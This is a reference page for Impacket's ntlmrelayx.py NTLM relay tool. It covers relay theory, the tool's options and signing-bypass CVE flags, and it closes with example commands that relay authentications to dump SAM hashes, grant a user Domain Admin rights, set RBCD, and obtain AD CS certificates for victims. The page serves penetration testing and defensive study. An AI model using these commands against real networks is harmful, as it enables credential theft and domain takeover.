---
authors: ShutdownRepo
category: impacket
---

# ntlmrelayx.py

[ntlmrelayx.py](https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py) is Impacket's [NTLM relay](https://www.thehacker.recipes/ad/movement/ntlm/relay) tool. It listens for incoming authentications on several protocols and relays them to one or more targets, then performs an attack with the relayed privileges. It is the successor of the old `smbrelayx.py` and is one of the most feature-rich tools in Impacket.

## Theory

NTLM relay abuses the fact that NTLM authentication is **not bound to the channel it travels on**. If an attacker can coerce or capture a victim's NTLM authentication (via [coercion](https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications), [poisoning](https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/llmnr-nbtns-mdns-spoofing), rogue WPAD, etc.), that authentication can be forwarded to a third system where the victim has privileges. `ntlmrelayx.py` automates the server side (receiving the auth) and the client side (relaying it and running an attack).

Whether a relay succeeds depends on **signing / channel binding** on the target protocol (relaying to SMB requires signing not enforced; relaying to LDAP(S) requires channel binding not required). [CheckLDAPStatus.py](checkldapstatus.py.md) and NetExec help assess this.

## Listeners (servers)

`ntlmrelayx.py` starts SMB, HTTP(S), WCF, RAW, RPC, WinRM, MSSQL and RDP servers by default. Each can be disabled (`--no-smb-server`, `--no-http-server` and so on) and re-ported (`--smb-port`, `--http-port` and so on).

* `-ip`/`--interface-ip`: interface to bind the relay servers to.
* `-6`/`--ipv6`: also listen on IPv6.
* `--https` / `--certfile` / `--keyfile`: TLS on the HTTP relay server.
* `-wh HOST` / `-wa N`: serve a WPAD file (Proxy Authentication attack), optionally prompting for auth `N` times (pre-MS16-077 clients).
* `-r URL` / `--serve-image PATH`: redirect HTTP requests / serve an image to trigger authentication.

## Targets

* `-t`/`--target`: a single target as `IP`, `hostname` or URL (`smb://`, `ldap://`, `ldaps://`, `http://`, `mssql://` and so on), optionally `domain\user@host:port`.
* `-tf FILE` (+ `-w` to watch the file for changes): a list of targets.
* `--no-multirelay`, `--keep-relaying`, `-ra`/`--random`: multi-host relay behaviour.

## After a successful relay

By default, relaying to **SMB** dumps SAM hashes; relaying to **LDAP** runs the ACL/escalation attacks. The behaviour is controlled by:

* `-c COMMAND` / `-e FILE`: execute a command / a local file on the target (SMB, RPC).
* `--dump-lsa`, `--enum-local-admins`: also dump LSA secrets / enumerate local admins.
* `-i`/`--interactive`: drop into an interactive `smbclient`, LDAP console or SQL shell instead of running an attack.
* `-socks`: keep the relayed session open and expose it through a **SOCKS** proxy (`-socks-address`, `-socks-port`) for use with other tools. One of the most powerful modes: capture once, use the session repeatedly.
* `-l`/`--lootdir`, `-of`/`--output-file`, `-dh`/`--dump-hashes`: where loot and captured hashes are written.

## LDAP attacks (relaying to LDAP/LDAPS)

* ACL escalation: `--escalate-user USER` (grant rights to an existing user) or, by default, add a Domain Admin. Toggles: `--no-da`, `--no-acl`, `--no-validate-privs`, `--no-dump`.
* `--add-computer [NAME [PASSWORD]]`: add a computer account (for RBCD / further attacks).
* RBCD: `--delegate-access` (+ `--delegate-target`, `--sid`) writes `msDS-AllowedToActOnBehalfOfOtherIdentity` on the relayed computer.
* `--shadow-credentials` (+ `--shadow-target`, `--pfx-password`, `--export-type`, `--shadow-replace`): [Shadow Credentials](https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials) (writes `msDS-KeyCredentialLink` for PKINIT).
* Loot: `--dump-laps`, `--dump-gmsa`, `--dump-adcs`, `--dump-pre2k`, `--dump-info-attr`, `--add-dns-record`.

## AD CS (ESC8) and other relays

* `--adcs` (+ `--adcs-ces`, `--template`, `--altname`, `--altsid`, `--enum-templates`): relay to AD CS web enrollment to obtain a certificate for the victim ([ESC8](https://www.thehacker.recipes/ad/movement/adcs/certificate-templates)).
* `--rpc-attack`/`-rpc-mode` (`TSCH`/`ICPR`), `-rpc-use-smb`, `-icpr-ca-name`: relay DCE/RPC attacks.
* `--sccm-policies` / `--sccm-dp`: SCCM secret-policy and Distribution-Point attacks.
* IMAP: `-k`/`--keyword`, `-m`/`--mailbox`, `-a`/`--all`, `-im`/`--imap-max`.

## Signing / MIC bypass CVEs

* `--remove-mic`: drop the MIC to exploit **CVE-2019-1040**.
* `--remove-sign-seal`: strip SIGN/SEAL negotiate flags to exploit **CVE-2025-33073**.
* `-remove-target`: attempt the CVE-2019-1019 target-removal trick.
* `--reauth-bypass` (+ `--reauth-bypass-hashes`): defeat enforced signing by opening a session with a supplied low-privilege account and relaying under its session.
* `-machine-account`/`-machine-hashes` (+ `-domain`): machine credentials used to obtain a session key for signing.

```bash
# Relay to SMB, dump SAM on any host where the victim is admin (multi-relay)
ntlmrelayx.py -tf targets.txt -smb2support

# Relay to LDAPS and escalate a controlled user to Domain Admin rights via ACLs
ntlmrelayx.py -t ldaps://dc01.domain.local --escalate-user controlled_user

# Relay a coerced computer's auth to LDAP and configure RBCD on it
ntlmrelayx.py -t ldaps://dc01.domain.local --delegate-access --no-dump --no-da

# Keep sessions open and expose them through SOCKS
ntlmrelayx.py -tf targets.txt -smb2support -socks

# AD CS ESC8: relay to the web enrollment endpoint to get a cert for the victim
ntlmrelayx.py -t http://adcs.domain.local/certsrv/certfnsh.asp --adcs --template Machine
```

> [!TIP]
> `ntlmrelayx.py` is only the relaying engine; it is almost always paired with a **coercion** ([PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce](https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/coercions)) or **poisoning** (Responder/mitm6) technique to generate the authentications to relay. See [NTLM relay on The Hacker Recipes](https://www.thehacker.recipes/ad/movement/ntlm/relay) for the full methodology.
